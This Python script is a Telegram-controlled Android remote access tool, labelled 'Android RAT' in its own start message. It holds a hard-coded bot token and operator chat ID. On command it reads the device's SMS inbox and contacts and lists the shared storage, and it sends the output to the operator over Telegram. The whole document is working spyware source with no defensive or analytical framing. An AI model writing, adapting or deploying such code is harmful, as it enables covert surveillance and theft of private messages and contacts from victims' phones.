import telebot
import os

BOT_TOKEN = '9254713009:AAF19L9ulQeIc5d2Qluf7hwxPOWFarlkirk'
CHAT_ID = 8546931997

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start'])
def start(message):
    if message.chat.id == CHAT_ID:
        bot.send_message(message.chat.id, "Android RAT Online. Ready.")

@bot.message_handler(commands=['sms'])
def get_sms(message):
    if message.chat.id == CHAT_ID:
        try:
            sms_list = os.popen("content query --uri content://sms/inbox").read()
            bot.send_message(message.chat.id, f"```\n{sms_list[:4000]}\n```", parse_mode='Markdown')
        except Exception as e:
            bot.send_message(message.chat.id, f"Error: {e}")

@bot.message_handler(commands=['contacts'])
def get_contacts(message):
    if message.chat.id == CHAT_ID:
        try:
            contacts = os.popen("content query --uri content://contacts/people").read()
            bot.send_message(message.chat.id, f"```\n{contacts[:4000]}\n```", parse_mode='Markdown')
        except Exception as e:
            bot.send_message(message.chat.id, f"Error: {e}")

@bot.message_handler(commands=['files'])
def get_files(message):
    if message.chat.id == CHAT_ID:
        try:
            files = os.popen("ls /sdcard/").read()
            bot.send_message(message.chat.id, f"```\n{files}\n```", parse_mode='Markdown')
        except Exception as e:
            bot.send_message(message.chat.id, f"Error: {e}")

bot.polling(none_stop=True)
